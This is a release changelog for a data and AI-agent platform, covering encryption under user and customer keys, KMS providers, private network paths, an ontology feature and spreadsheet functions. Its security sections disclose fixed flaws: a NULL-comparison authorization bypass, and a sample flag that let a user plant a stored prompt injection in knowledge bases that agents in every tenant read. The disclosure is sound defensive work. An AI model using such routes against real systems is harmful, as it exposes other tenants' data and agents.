- **Swarm run traces under each user's key** (R449). What a run keeps of what
  was said (its input and output, each step's input, output, thinking, tool calls,
  memory, passages and extractions, what passed along each link, the state of a
  run still going or parked, and the reply kept for an `Idempotency-Key`) is sealed
  by the app under its owner's user key. Nothing to set up, and nothing stops
  working: Swarm Traces and Quality trends read through the server, and Quality
  trends gets the scores alone. The figures, statuses, error messages and the graph
  snapshot, which is the swarm's definition, stay readable. A run never fails
  because of a key: a step that cannot be sealed keeps its figures and loses its
  text. A checkpoint that cannot be sealed is not written, and a run whose state
  cannot be opened stays parked and says why, rather than read as already resumed.
  Older rows are sealed by the same hourly pass and **Encrypt stored files**. Not
  yet covered: the text an approval request shows its approvers.
- **Model call traces under each user's key** (R448). What a model call keeps
  of what was said (the prompt, the messages and system prompt, the tool calls,
  the reply) is sealed by the app under its owner's user key, which a customer
  key wraps when the user is a customer's member. Nothing to set up, and nothing
  stops working: the Traces page, its search and the Agent Chat inspector read
  through the server. The model, tokens, cost, latency, status and error message
  stay readable, as do the request keys budgets and the reprice sweep ask
  Postgres about; any other key is sealed, one added later too. A model call
  never fails because of a key: a trace is what budgets add up, so one whose
  owner's key cannot be had keeps its figures and loses its text. Older traces
  are sealed by the hourly pass (`TRACE_SEAL_PER_PASS`, 2000) and **Encrypt
  stored files**. Swarm run traces are a separate store, and next.
- **Swarm chats and AI Analyst threads under each user's key** (R447). A swarm
  chat's transcript, flow state and title, and an analysis's turns (questions,
  SQL, write-ups, samples of result rows) and title, are now encrypted by the
  app under their owner's user key, as Agent Chat is. Both pages read and write
  them through the server, for the signed-in user's own rows only; a scheduled
  analysis opens and reseals on the server. One that cannot be opened says why
  and is never saved over: a swarm chat does not open, and what you ask after
  an unreadable analysis starts a new one. Older rows are encrypted by the same
  hourly pass and button as chats (`CHAT_SEAL_PER_PASS`). Nothing to set up,
  and no migration. Not covered yet: model call traces, and the notification a
  scheduled analysis leaves. See
  [Key management → Chat history](./docs/KEY_MANAGEMENT.md#chat-history).
- **Agent Chat history under each user's key** (R446). Every Agent Chat
  message (its text, and its metadata: citations, the knowledge-base passages
  it quotes, a generated document's name and thumbnail) and every
  conversation's title is now encrypted by the app under its owner's user
  key. Erasing the key, destroying the customer key or the customer revoking
  it leaves them unreadable. The chat page used to read and write these rows
  from the browser, which holds no key; it now goes through the server, for
  the signed-in user's own conversations only (deleting stays in the
  browser). A message that cannot be opened says so in its bubble instead of
  breaking the conversation. A generated document's storage path stays
  readable so chat retention can still delete the file. Chats kept before are
  encrypted by the hourly stored-files pass (`CHAT_SEAL_PER_PASS`, 2000 by
  default) or by **Encrypt stored files**, in the same audited row. Nothing
  to set up, and no migration. Not covered yet: swarm and AI Analyst chats,
  and the prompts kept in model call traces. See
  [Key management → Chat history](./docs/KEY_MANAGEMENT.md#chat-history).
- **Agent memory under each user's key** (R445). What an agent keeps about a
  person between turns (long-term memory items, each conversation's rolling
  summary, and its scratchpad) is now encrypted by the app under that
  person's user key, like their credentials and generated documents. Erasing
  the user's key, destroying their customer key or the customer revoking it
  leaves it unreadable, and the agent answers without it. Recall still finds
  an item by a word in Postgres: an item's keywords are its words hashed with
  an HMAC key derived from the user key (a blind index), never the words. The
  agent's Memory tab reads the items through the server and marks each
  encrypted one with a lock. Memory kept before is read as it is and
  encrypted by the hourly stored-files pass (`MEMORY_SEAL_PER_PASS`, 1000 by
  default) or by **Encrypt stored files**, in the same audited row. Nothing
  to set up, and no migration. See
  [Key management → Agent memory](./docs/KEY_MANAGEMENT.md#agent-memory).
- **Keys & encryption, for beginners** (R444). A new handbook page,
  **Docs → Govern & operate → Keys & encryption**, and a rewritten opening
  for [Key management](./docs/KEY_MANAGEMENT.md#start-here) explain the keys
  from the beginning: what is encrypted with no setup at all, the one secret
  to keep (`PROVIDER_CREDS_SECRET`) and what to do if it is lost, envelope
  encryption in plain words, what an external KMS and a customer key each add,
  which setup suits whom, and tutorials for checking, backing up, rotating,
  moving to a KMS, giving a customer their own key and erasing one person's
  data. Both say plainly that none of it has to be set up: an external KMS
  and customer keys are optional, and nothing is turned off without them.
  SECURITY.md's coverage line is brought up to date (documents, dataset
  copies and lakehouse files are under the keys since R440–R443). The
  **Credential encryption key** and **Customer keys** cards say the same and
  link the guide ("No external key provider configured, and none is needed"),
  and name Cloud KMS on Cloud Storage beside AWS KMS on S3. The guide also
  tells encryption BYOK apart from the platform's other BYOK, your own model
  provider API key.
- **No key work for a lakehouse that does not use customer keys** (R444).
  While lakehouse files are not under customer keys (`LAKEHOUSE_SSE_KMS`
  off, the default for the bundled SILO and MinIO), opening the lakehouse no
  longer reads the customer keys, the schema list or the catalog's folders
  every few seconds; it read them to decide nothing.
- **A lost deployment secret says its way out** (R444). A save refused
  because a user's key is locked by a deployment key the server no longer
  holds now says what to do if that key is gone for good (erase the user's
  key; their next save makes a new one), and so does the count on the
  Customer keys card.
- **Customer keys on a lakehouse in Cloud Storage** (R443). A lakehouse on
  Google Cloud Storage (through its S3-compatible endpoint) is now covered by
  customer keys in Cloud KMS, as one on S3 is by keys in AWS KMS: a schema's
  new files, Delta Sharing snapshots, model artifacts, experiment files and
  staged rows are written under the key, named by Cloud Storage's own
  `x-goog-encryption-kms-key-name`; an upload URL signs it; the move pass uses
  Cloud Storage's copy. `LAKEHOUSE_SSE_KMS=auto` is on for Cloud Storage's
  global, regional and Private Service Connect endpoints. Cloud Storage
  documents the header for uploads only, and the engine sends it on every
  request for a covered folder (measured), so the app first asks the store: a
  test object written, written in parts, read, listed and deleted with the key
  named on each request. Until the store takes all of it, the engine names the
  key nowhere, new files are written under the bucket's own encryption and moved
  under the key by the pass, and the card says what the store refused; a key's
  **Check** makes the same round trip. Not covered: a Spark run's staging on
  Cloud Storage (S3A names keys with SSE-KMS only), and Azure Blob, which
  cannot hold the lakehouse. No migration. See
  [Key management → On Cloud Storage](./docs/KEY_MANAGEMENT.md#on-cloud-storage).
- **Model artifacts and run staging under customer keys** (R442). A customer
  key in AWS KMS that covers its members' lakehouse files (R440) now also
  covers what they keep beside the lake: their models' artifacts
  (`ml-artifacts/<model>/`), their notebook experiments' saved files, and the
  rows their pipelines and ML runs stage. A sandbox uploads through a
  presigned URL, and for a covered owner the app signs the key's headers into
  it, so the store refuses the upload unless it arrives under that key; the
  rows a read stages are written by the engine under it, and a Spark run's
  staged write carries it. No runtime image change: the code that uploads is
  sent by the app with each run. Assignments, removals and **Re-encrypt
  lakehouse files** move model artifacts and experiment files by their
  owner, and the pass line counts models and runs; the card says how many
  models each key covers, and a destroy names the models left under the
  customer's key. Found and fixed on the way: the Spark cluster's scoped
  credential allowed no use of a KMS key, so on AWS a Spark run could not read
  a covered schema's files; it now allows `kms:Decrypt` (and
  `kms:GenerateDataKey` to write) through S3 in the bucket's region only. Not
  covered, and said: a pipeline ejected to code before this release stages
  under the store's own encryption until ejected again, and an artifact of a
  deleted model is left as it is. No migration. See
  [Key management → Lakehouse files](./docs/KEY_MANAGEMENT.md#lakehouse-files).
- **Generated documents and dataset copies under their owner's key** (R441).
  The documents chat generates and the columnar copies of uploaded datasets
  live in Supabase Storage, which cannot encrypt under a customer's key, so
  the app now encrypts each one itself, under its owner's user key (AES-256-GCM
  in 1 MiB chunks, each bound to the object's path and its place in the file).
  Every customer key covers its members' files whatever its kind, held by the
  app or in any KMS; destroying it, revoking it, or erasing one user's key
  leaves those files unreadable, and moving a user rewrites none. A document
  is stored and fetched through `/api/chat-docs`, for its owner only, and one
  whose key is gone says why rather than "expired". A dataset copy is opened
  into the local cache, and each process asks for its key again before using
  it. Files stored before are encrypted by an hourly pass
  (`STORED_FILES_PER_PASS`, 25) and by **Encrypt stored files** on the
  Customer keys card, audited as `security.stored_files.seal`; a file under a
  key that is gone is left as it is. New settings: `CHAT_DOC_MAX_BYTES`
  (50 MB), `CHAT_DOC_PER_MINUTE` (30). Not covered, and said: chat messages
  with each document's thumbnail, a dataset's rows, and profile pictures. No
  migration.
- **Lakehouse files under customer keys** (R440). A customer key in AWS KMS
  now also covers its members' lakehouse files when the lakehouse is on S3:
  the store encrypts every file of their schemas under the customer's key
  (S3 SSE-KMS), so a customer who disables or revokes the key stops the store
  serving them, while queries, Spark and Delta Sharing read the same files as
  before. Each covered schema's folder gets the store's credential carrying
  the key, so every write lands under it, including Delta Sharing snapshots
  and small writes DuckLake would otherwise keep in its catalog. An
  assignment copies the members' existing files in place under the key, and
  removing it puts them back; **Re-encrypt lakehouse files** on the Customer
  keys card does it for every schema, and every pass is audited
  (`security.lakehouse_files.reencrypt`). **Check** has the store write a test
  file under the key. A file the store refuses names its schema and customer
  key. `LAKEHOUSE_SSE_KMS` (`auto`, on for AWS S3; `on`; `off`) decides
  whether the store is asked; the card says, per key, why one does not cover
  files (held by the app, another provider, another region, an alias). A key
  destroyed in the app leaves its members' files under the customer's KMS
  key, and none is moved off it. No migration. See
  [Key management → Lakehouse files](./docs/KEY_MANAGEMENT.md#lakehouse-files).
- **Customer keys and user keys** (R438). Every user's stored credentials are
  now under that user's own key, wrapped by the deployment's key, and **Admin
  → IAM → Settings → Customer keys** creates a key per customer: held by the
  app, or a key in the customer's own AWS KMS, Azure Key Vault or Managed
  HSM, Cloud KMS, OCI Vault or Vault Transit, which the app calls as its own
  identity. Assign IAM groups or users to it and their user keys are wrapped
  by it at once; a change to a group's members (in Admin or over SCIM) moves
  them too. **Erase a user's key**, **Destroy** a customer key (by typing its
  name), or the customer revoking their own key, and what those users stored
  becomes unreadable, nobody else's, within `DATA_KEY_CACHE_SECONDS` (300 by
  default). Moving a user between customers re-wraps one key; no value is
  re-encrypted. A user whose groups name two customer keys is refused a save
  rather than guessed at, and an assignment that would cause it is refused,
  naming the other key. A key that cannot be had is an error saying why
  (erased, destroyed, refused by the customer's KMS); a value is never
  written under another key in its place. No customer's KMS is on the
  startup path. Erasure in the app does not reach a backup taken before it;
  a customer key deleted in its own KMS does. Chat history, documents and
  lakehouse files are not under these keys yet: KEY_MANAGEMENT.md has the
  design. Needs migration `20261105000000`.
- **The credential key can live in OCI Vault** (R437). `KMS_PROVIDER=oci` with
  `KMS_KEY_REF` set to a key's OCID and `OCI_KMS_CRYPTO_ENDPOINT` to its
  vault's cryptographic endpoint: the data key is encrypted by the key's
  current version, HSM-protected, software-protected or in your own key
  manager through OCI External KMS, and decrypted once per process start.
  Every call carries the same associated data; an answer naming another key
  or version is not used, and decrypt is asked at the row's own key and
  version. The app signs every request as its own OCI identity: an instance
  principal (a compute instance or OKE node in a dynamic group), a resource
  principal, or an API key from the config file `oci setup config` writes,
  checked against its fingerprint. `KMS_REQUIRE_PRIVATE` refuses a vault
  address that is public, which a service gateway's are; a Private Service
  Access endpoint passes. The settings card proves the permission with a test
  encrypt and decrypt and shows the key's protection mode, shape, current
  version and rotation when it may read them. Request signing is proved
  against the OCI Go SDK's test vectors; tested against floci-oci, not yet a
  real OCI tenancy. Every external provider the design named is now built.
- **The credential key can live in Google Cloud KMS** (R435). `KMS_PROVIDER=gcp`
  with `KMS_KEY_REF` set to a key's resource name
  (`projects/<p>/locations/<l>/keyRings/<r>/cryptoKeys/<k>`): the data key is
  encrypted by the key's primary version, in software, Cloud HSM or an
  external key manager (Cloud EKM), and decrypted once per process start.
  Every byte string carries its CRC-32C both ways and every call the same
  additional authenticated data; the stored data key names its version, and
  decrypt is asked at the row's own key. The app signs in as its own Google
  identity: the metadata server (Compute Engine, GKE, Cloud Run), workload
  identity federation from any other cloud, impersonation, or a service
  account key (`GOOGLE_APPLICATION_CREDENTIALS`). `GCP_KMS_ENDPOINT` takes a
  regional or Private Service Connect endpoint, and `KMS_REQUIRE_PRIVATE`
  refuses a public one. The settings card proves the permission with a test
  encrypt and decrypt, so the least-privileged role passes, and shows the
  key's protection, primary version and rotation when it may read them.
  Tested against floci-gcp, not yet a real Google Cloud account.
- **An Enterprise Ontology guide and a modelling guide** (R433). In the app,
  `/docs/ontology/guide` (what an ontology is, how it differs from a semantic
  layer and a knowledge graph, a first hour with the sample, reading the
  graph) and `/docs/ontology/modelling` (object types, derived properties,
  value types, links and cardinality, metrics and the worked double-count
  example, rules, actions, writing for AI, patterns, common mistakes, a
  glossary); in the repository, `docs/ONTOLOGY_GUIDE.md`. Every expression
  they teach with is run on the sample by a test and must appear in both as
  printed.
- **The credential key can live in Azure Key Vault or an Azure Managed HSM**
  (R431). `KMS_PROVIDER=azure` with `KMS_KEY_REF` set to the key identifier
  (`https://<vault>.vault.azure.net/keys/<name>`) keeps the key-encrypting
  key in Key Vault, and switching is the same rotation as for Vault and AWS
  KMS. The data key is wrapped with `wrapKey` (RSA-OAEP-256 for an RSA key,
  A256KW for a Managed HSM AES key) and stored only after `unwrapKey` has
  given back the same bytes. The stored data key names the key version that
  wrapped it, so a key rotated in Key Vault keeps unwrapping what its older
  versions wrapped, and unwrap refuses a key identifier that is not a version
  of the row's own key. The app signs in as its own Entra ID identity, in
  `DefaultAzureCredential`'s order: a client secret, a client certificate,
  AKS workload identity, or a managed identity (the instance metadata service,
  or App Service and Container Apps). The first source that is configured is
  used. No Azure SDK. The settings card shows the key's version, what
  protects it (software, a Premium vault's HSMs, a Managed HSM pool), its
  recovery level with a warning while purge protection is off, the endpoint
  and its network path, and who the app signs in as. `KMS_REQUIRE_PRIVATE`
  refuses a Key Vault call that would go to a public address; the Entra ID
  sign-in, which has no private endpoint, is not held to it. Tested against
  the lowkey-vault emulator over TLS under a real `*.vault.azure.net` name,
  not yet against a real Azure subscription.
- **The credential key can live in AWS KMS** (R429). `KMS_PROVIDER=aws`
  with `KMS_KEY_REF` naming a KMS key keeps the key-encrypting key in AWS
  KMS, as `vault` does in Vault Transit, and switching is the same rotation.
  The data key is generated by AWS KMS (`GenerateDataKey`), unwrapped once
  per process start, and stored only after `Decrypt` has given back the same
  bytes. Every call carries the encryption context
  `agentswarms:purpose=credential-data-key`, so a key policy can allow this
  use and nothing else. `Decrypt` names the key it expects, so a wrapped key
  from any other KMS key is refused by AWS. The app signs as its own AWS
  identity, in the SDKs' order: `AWS_*` keys, web identity (EKS IRSA, any
  OIDC federation), ECS or EKS Pod Identity container credentials, or an EC2
  instance profile (IMDSv2 only). The first source that is configured is
  used, and its failure is the error. No AWS SDK: a shared SigV4 signer,
  checked against the published AWS test suite. The settings card shows the
  key, its state, where its material is kept (the KMS HSMs, a CloudHSM
  cluster or an external key store), the endpoint and its network path, and
  who the app signs as. `AWS_USE_FIPS_ENDPOINT` and `AWS_ENDPOINT_URL_KMS`
  (a VPC endpoint) are read. `KMS_REQUIRE_PRIVATE=true` refuses a KMS or STS
  call that would go to a public address, before anything is sent, and
  audits it. Tested against LocalStack and the SigV4 vectors, not yet
  against a real AWS account.
- **Iceberg catalogs over private paths** (R428, private connectivity
  Phase 3, its last family). The lakehouse engine calls a catalog itself, so
  a catalog on a private endpoint keeps its name and resolves privately. The
  add-catalog form's **Network** box has **Check network path**: where the
  endpoint and the OAuth2 server resolve from the app server, private or
  public, with the certificate of an https name. **Require a private network
  path**, per catalog and off by default, attaches the catalog only when
  both names resolve only to private addresses. It is checked at every attach
  and again at every engine sync, which detaches a catalog whose name stops
  resolving privately and shows the reason on its row. It can be turned on
  from a saved catalog's row, which checks first. Refusals and changes are
  audited. A proxy does not count: measured on the running image, the engine
  takes `HTTP_PROXY` for every request, https included, while the app's own
  calls use `HTTPS_PROXY` for https. A catalog refused before anything is sent
  (the metadata address, or this rule) no longer reads "The catalog did not
  answer".
- **Private endpoints for BigQuery, Redshift and Athena** (R426, private
  connectivity Phase 3). These engines are called at a host the app builds;
  when private DNS does not resolve it privately, a connection's new
  **Private endpoint** names the endpoint itself: a Private Service Connect
  name for BigQuery (the token is fetched through the same endpoint), or an
  interface endpoint's `vpce-…` name for Redshift's Data API or Athena. Only
  that engine's own names in the connection's region are accepted, since the
  requests are signed; a save naming anything else is refused with an
  example. The path report, **Require a private network path** and the
  shared-secret host check all follow the endpoint.
- **Databases and warehouses over private paths** (R424, private connectivity
  Phase 3). A connection's **Network** box says how its engine is reached
  privately: RDS, Cloud SQL and Azure private endpoints keep their names,
  Snowflake PrivateLink takes the account with `.privatelink`, Databricks and
  Synapse keep theirs under a private DNS zone. **Test connection** reports how
  it was reached ("Reached direct to 10.0.4.7 (private)"). **Require a private
  network path**, per connection and off by default, refuses every connection
  before it is opened unless the host resolves only to private addresses; a
  Postgres, MySQL or SQL Server connection is always direct, so the proxy does
  not count for it, while an HTTPS engine's calls may leave through the proxy,
  which does. It covers queries, tests, table listings and ETL runs; a refusal
  from Test connection is audited (`warehouse.private_path.refused`).
- **Object storage over private paths** (R422, private connectivity Phase 3).
  A catalog source's **Network** box says how each provider is reached
  privately: an S3 interface endpoint (AWS now takes an optional Endpoint
  URL), a GCS Private Service Connect name, or Azure Private Link's own name
  resolved privately. Adding a source reports how it was reached ("Reached
  direct to 10.0.4.7 (private)"). **Require a private network path**, per
  source and off by default, refuses every read before it is sent unless the
  store resolves only to private addresses: crawls, queries, lake mounts and
  ETL runs; a refusal while adding a source is audited
  (`storage.private_path.refused`). With `BLOCK_PRIVATE_NETWORK_FETCH` on, the
  clouds' own storage names may still resolve privately (a private endpoint),
  decided per redirect hop; any other host stays under the switch.
- **One default model, and a section's own model always first.** Every
  surface that calls a model — agent chat, swarm nodes, BI, Ask over an
  ontology, AI in SQL, the Sheets assistant, document reading, memory,
  knowledge-graph extraction, Q&A indexing, the ETL / SQL / skill generators,
  the ML assistant, embeds and notebooks — now resolves its model in one
  place (`providers/defaultModel.server`). A model chosen in an agent, a node,
  a picker or a section runs when the person can use it; when nothing is
  chosen, or the choice can't run for them (its provider isn't connected, or
  their IAM model rules don't allow it, or the provider answers that it
  doesn't know the model), the call runs on the default instead, and the
  trace records `model_fallback` with what was chosen and why it couldn't
  run. A default that can't run either is an error naming both and where to
  change it. Before, each surface had its own fallback — five different
  models across a dozen places, plus the environment — and a disallowed or
  unconnected choice failed instead of falling back. Graph extraction, Q&A
  indexing and memory used to run only on the operator's OpenRouter key; they
  now run on the person's own connection to the chosen provider. Ask and
  Draft from tables over an ontology have the model picker other pages have,
  and an answer's trust envelope names the model that planned it. In
  **Traces**, a call that fell back is marked _fallback_ in the list, and its
  detail says which model could not run and why.

- **Publishing an ontology runs its verified questions first.** Each one's
  plan is compiled and run against the draft about to be published; when a
  change breaks one (a renamed property, a removed link) the publish dialog
  lists it, and publishing over it needs a tick on **Publish anyway**. Each
  version, and its audit entry, keeps how its questions did, and **Versions**
  shows it. Ask also got better on smaller models: the prompt carries two
  worked plans in the ontology's own names, a field a model writes as `null`
  counts as absent instead of a broken plan, and a refusal says why and which
  model planned it — before, gpt-4o-mini answered "how many orders each month"
  with a bare "No valid plan could be made". An ontology's description can
  now be edited from its Overview (it is what the gallery shows and what the
  AI reads first), and Ask labels a monthly answer "Jan 2024", as the Metrics
  tab does, instead of `2024-01-01`.
- **Fixed: a server-to-server model call ignored the memory settings it
  sent.** AI in SQL, document reading, the Sheets assistant and headless swarm
  nodes call the chat route with memory switched off; with no session to read
  an agent's stored settings, the route used the defaults and dropped the
  call's own, so their traces said short-term memory was on. Nothing was read
  from or written to memory on that path; the trace now says what applied.

- **Enterprise Ontology** (Data & BI → Enterprise Ontology). Describe the business
  once — object types bound to lakehouse tables, properties and value types,
  interfaces, links read both ways (through a key or a join table), certified
  metrics, rules and typed actions — and work in those terms:
  - **Explore** objects with search, filters and search-around up to four links;
    each object opens with its properties, the rules it breaks, its metrics, what
    it links to and its actions; **Graph** draws an object's neighbourhood.
  - **Metrics** group through to-one links only, so a total never double counts
    through a fan-out (refused with the reason).
  - **Rules** in words and as checks against the data, plus the rules the model
    implies (keys, required properties, value types, link targets).
  - **Ask** in words: planned by AI over the ontology, never free SQL, refused
    when it cannot answer; every answer has a trust envelope. Verified questions
    answer without a model call and re-run as an evaluation suite.
  - **Actions** are the only way the ontology changes data: criteria, approval,
    agents propose by default, and an edit log with before and after.
  - **Versions and proposals**: an autosaved, revision-checked draft; published
    versions with what changed and what breaks; grantees propose, the owner merges.
  - **IAM**: share as resource type _Ontology_; a share can hide properties and
    filter rows (`Type.property`, `{{user.<key>}}` tokens), applied in every query,
    the agent tool included. Restricted properties are the owner's only.
  - **Audit and history**: creates, publishes, proposals, rule runs, questions,
    evaluations and every action are audited; every query is in the asker's
    Lakehouse history as its SQL, and its audit entry carries `via: ontology:<what>`.
  - **Agents**: the `ontology_query` tool, deny-by-default by ontology.
  - **Apache Ossie** export and import (semantic model, ontology, mapping;
    lossless round trip through an `AGENTSWARMS` extension), OWL (Turtle), JSON.
  - Start from the **Northwind Outfitters** sample, a draft measured against your
    tables (with optional AI descriptions), an import, or blank.
    **Upgrading:** push migration `20261030000000_enterprise_ontology.sql`
    (`npx supabase db push --include-all`). New limits `ONTOLOGY_MAX_ROWS` (5000)
    and `ONTOLOGY_MAX_SPEC_KB` (4096).

- **Private connectivity to hosted models.** LLM provider calls — chat,
  embeddings, model listing and connection tests — now honour the corporate
  proxy (`HTTPS_PROXY` / `HTTP_PROXY` / `NO_PROXY`), like the warehouse and SaaS
  connectors already did, so a proxy-only network can reach a hosted model; the
  link-local / cloud-metadata block is still applied to the target first.
  Bedrock, Vertex AI and OCI Generative AI each take an optional **Private
  endpoint URL** (an AWS PrivateLink `vpce` name, a Vertex Private Service
  Connect `*.p.googleapis.com` name, an OCI `*.pe.*` name); it must be an https
  address on the provider's own domain, the signed request is sent to it, and
  the Vertex OAuth token follows the PSC name. Azure OpenAI refuses a
  `*.privatelink.*` hostname with guidance to use the resource's own name. An
  empty override keeps the public hostname, which is what private DNS and a VPN
  rely on. See [Private connectivity for GenAI](./docs/PRIVATE_GENAI_CONNECTIVITY.md).
- **See, and require, the network path a model call takes.** Each provider's
  dialog has a **Network** section: _Public_ (the default), _Private DNS_ (the
  same hostname, resolving privately over a private zone or a VPN), or _Private
  endpoint URL_, which lists the hosts it accepts. A passing Test & Connect now
  says how the call went — through the proxy, or direct to a private or a public
  address — and which TLS certificate the endpoint presented; Bedrock, Vertex AI,
  OCI, Azure and Claude Platform on AWS get a **Check network path** button that
  needs no credentials. **Require a private network path**, per provider and off
  by default, refuses (and audits) any call to that provider that would leave
  directly for a public address — including each redirect hop — so a missing
  private DNS zone fails instead of quietly using the internet; a call through
  the proxy is allowed. `GENAI_REQUIRE_PRIVATE` sets the starting value for new
  integrations only. The route-all LLM gateway switch now names the providers it
  cannot carry, and with it on their cards say so.
- **Claude Platform on AWS** as a provider: Claude through the first-party API,
  billed to your AWS account. It takes the workspace's region and ID and either
  an API key from the AWS console or AWS access keys (SigV4), and an optional
  PrivateLink endpoint. It is in every model picker. Apply the migration above
  before saving one.
- **Settings → API Keys covers every key this instance issues and every
  credential you've connected** (PR #95, completed in R385). The hub showed six
  kinds. It now also lists MCP app keys, notebook API keys, lakehouse share
  tokens, workflow and ETL trigger tokens and, for a superadmin, SCIM tokens —
  each listed and revoked in place through the same server function its own
  page uses — and the credentials kept for warehouses, catalog and storage
  sources, Iceberg catalogs, app connectors, Slack and Teams apps, Knowledge
  Base connectors, service integrations and an agent's n8n webhook. An ETL
  trigger token can now be revoked outright, not only rotated. The counts are
  honest: an expired key is not counted as live; provider keys are counted from
  both tables they can be stored in (the card said 0 with two connected); a
  website Knowledge Base source, or an agent whose n8n box is empty, is not
  counted as a credential; a count that cannot be read says so instead of 0;
  closing a panel refreshes the cards; and a revoke's confirmation appears once
  the list no longer shows the key. The credential panels read names only —
  never a credential column — into the browser.
- **Remove a saved LLM gateway or n8n connection** (R357). Both tabs on
  Integrations could save and disable one but never take it away. Each now has
  a Remove button once something is saved; it asks first, then deletes the
  stored URL and key, as a provider disconnect does.
- **Sheets: ASC and JIS** (R341): full-width and half-width ASCII and
  katakana, both ways. Sheets now computes 491 of Excel's 510 functions.
- **Sheets: ECMA.CEILING, and SINGLE and ANCHORARRAY typed** (R340).
  ECMA.CEILING is ISO.CEILING's name from Excel 2010's beta. `SINGLE(x)` and
  `ANCHORARRAY(A2)`, the forms an Excel file holds for `@x` and `A2#`, now work
  typed or pasted too. Sheets now computes 489 of Excel's 510 functions.
- **Sheets: CELL and INFO** (R339). CELL gives a cell's address, row, column,
  contents, type, number format code, alignment prefix, width and the
  workbook's file name, so `=MID(CELL("filename",A1),FIND("]",…)+1,255)` gives a
  sheet its own name. INFO gives what a browser can know. Sheets now computes
  486 of Excel's 510 functions.
- **Sheets: LINEST and LOGEST** (R337), with TREND and GROWTH now computed from
  the same least-squares fit: several x variables, `const`, the statistics
  rows, and collinear columns left out as Excel leaves them out. Sheets now
  computes 484 of Excel's 510 functions.
- **Sheets: eleven bond functions** (R336): PRICE, YIELD, DURATION, MDURATION,
  ACCRINT, the four ODD functions, AMORDEGRC and AMORLINC. Sheets now computes
  482 of Excel's 510 functions; the rest are listed in the adversarial queue.
- **Sheets: nineteen securities functions** (R335): the six COUP functions,
  DISC, INTRATE, PRICEDISC, RECEIVED, YIELDDISC, ACCRINTM, PRICEMAT, YIELDMAT,
  the three Treasury-bill functions, DOLLARDE and DOLLARFR, on Excel's five
  day-count bases, each checked against its page's example.
- **Sheets: twenty statistics functions** (R333): the t, F, z and chi-squared
  tests under their new names and old, COVAR, PEARSON, STEYX, SKEW.P, STDEVPA,
  VARPA, MODE.MULT, PROB, the three SUMX2 sums and BINOM.DIST.RANGE. formula.js's
  T.TEST ignored its tails and type and its F.TEST was wrong, so these are
  written here and checked against the pages and an independent oracle.
- **Sheets: CONVERT** (R332), with every unit on Excel's page, the SI prefixes
  on the metric units (squared or cubed on an area or a volume) and the binary
  prefixes on bits and bytes. formula.js's own CONVERT lacked units on that
  page, such as "F", "C" and "ft2".
- **Sheets: eighteen array, text and sheet functions** (R331): WRAPROWS,
  WRAPCOLS, EXPAND, ARRAYTOTEXT, VALUETOTEXT, SHEET, SHEETS, AREAS, NORMINV,
  NORMSINV, NORMSDIST and the seven byte functions (LENB, LEFTB…). SHEET follows
  the tabs as they are moved: the engine is now told their order.
- **Sheets: 31 math and engineering functions** (R330), from the 128 of Excel's
  510 that were `#NAME?`: the inverse hyperbolic and reciprocal trigonometric
  functions, FACTDOUBLE, MULTINOMIAL, SERIESSUM, SQRTPI, the .PRECISE
  roundings and ISO.CEILING, DELTA, GESTEP, ERF, ERFC and their .PRECISE forms,
  the four Bessel functions, MUNIT, MDETERM and MINVERSE. Each was checked
  against the examples on its page in Excel's documentation. formula.js was not
  used where it was wrong: ISO.CEILING, ERF between two limits, ERFC far out,
  and a Bessel order below 0.
- **Sheets: LAMBDA** (R328). LAMBDA was #NAME?, so a workbook that defined its
  own functions showed the values Excel last saved and never recomputed. Now
  a LAMBDA is called where it is written (`=LAMBDA(x, x*2)(3)`), by a LET name,
  or by a workbook name (`=DOUBLE(B2)`), recursion included, which stops at
  #NUM! at Excel's own depth. MAP, REDUCE, SCAN, BYROW, BYCOL, MAKEARRAY and
  ISOMITTED take one; a parameter in brackets may be left out. Downloads write
  LET's names and a LAMBDA's parameters as `_xlpm.x`: before, Excel read a
  downloaded `=LET(x,1,x+1)` as a workbook name it lacked.
- **Browser checks in CI** (R324). A second CI job builds the app, starts it,
  and loads the public pages in Chromium with Playwright: an uncaught page
  error, a console error, an error boundary, or a client-side navigation that
  does not happen fails it. The unit suite and the server-side route smoke
  never ran a page in a browser. `npm run test:e2e` runs them locally after a
  build (`E2E_CHANNEL=chrome` uses the Chrome you have). Signed-in pages are
  not covered yet.

### Security: 2026-11-06 schema audit

Found by reading what the migrated database actually ended up with, and proved by
attacking it as the real database roles. Details and measurements are in
`docs/security/assessments/2026-11-06-schema.md`. `docs/security/scripts/schema-audit.sql`
repeats the audit, and changes nothing. This was a schema audit and not a penetration
test: the running application was not tested over HTTP.

- **Anyone could read anyone's spend** (R454). `budget_spend_since` guarded itself with
  `IF NOT (auth.uid() = _user_id ...)`. Signed out, that comparison is NULL, the whole
  condition is NULL, and `IF NULL` does not refuse. A signed-in user could also read any
  credential's spend, by passing their own id with the credential's scope.
- **Any user could publish into every tenant's samples** (R454). Setting `is_sample` on
  their own table or knowledge base made it readable by everyone, and agents read
  knowledge bases, so that was a stored prompt injection across tenants. A trigger on
  all ten tables with the flag now refuses it from clients.
- **Any user could write into the shared sample datasets** (R454). The browser seeded
  them through two functions that took whatever it sent. Those are gone: the server
  seeds samples from the CSVs it ships with.
- **The contact form's checks could be skipped** (R454). A policy let anyone insert
  straight through the database API, past the validation, the rate limit and the
  honeypot. The form writes with the service role, and is unchanged.
- **The public avatars bucket took any file of any size** (R454). It now enforces 5 MB
  and PNG, JPEG, WebP or GIF itself. SVG is refused, because it can carry script.
- **The signed-out role no longer holds write grants** (R454). Row-level security was
  already refusing these, but it was the only thing doing so, on 164 of 169 tables.
  `TRUNCATE`, which ignores row-level security, is revoked from both client roles.

### Security: 2026-10-25 assessment

A full vulnerability assessment now lives in the repository and is repeatable:
the process, the pinned open-source scanners (osv-scanner, Grype, gitleaks,
hadolint, Semgrep) and a runnable `docs/security/scripts/scan.sh` are in
[docs/security/README.md](./docs/security/README.md), and each run leaves a
dated report under `docs/security/assessments/`. SECURITY.md links it.

- **Dependencies: `npm audit` 13 → 2 advisories.** `dompurify`, `handlebars`,
  `undici`, `zod`, `nodemailer` and `fast-uri` updated to their fixed versions;
  dev `vite`/`vitest` to the ones clearing the launch-editor and mocker
  advisories. `@mendable/firecrawl-js` is **removed** — no first-party code
  imported it, and it was the only `zod@3` and `axios` tree, so the now-dead
  `axios` override is gone too. The 2 remaining advisories are one unreachable
  `@azure/msal-node` finding, documented as accepted in SECURITY.md.
- **The code/RLS findings** from this assessment (one critical and a cluster of
  `SECURITY DEFINER`/RLS authorization gaps) are recorded in the dated report
  and fixed in the commits that follow, each validated from the UI.
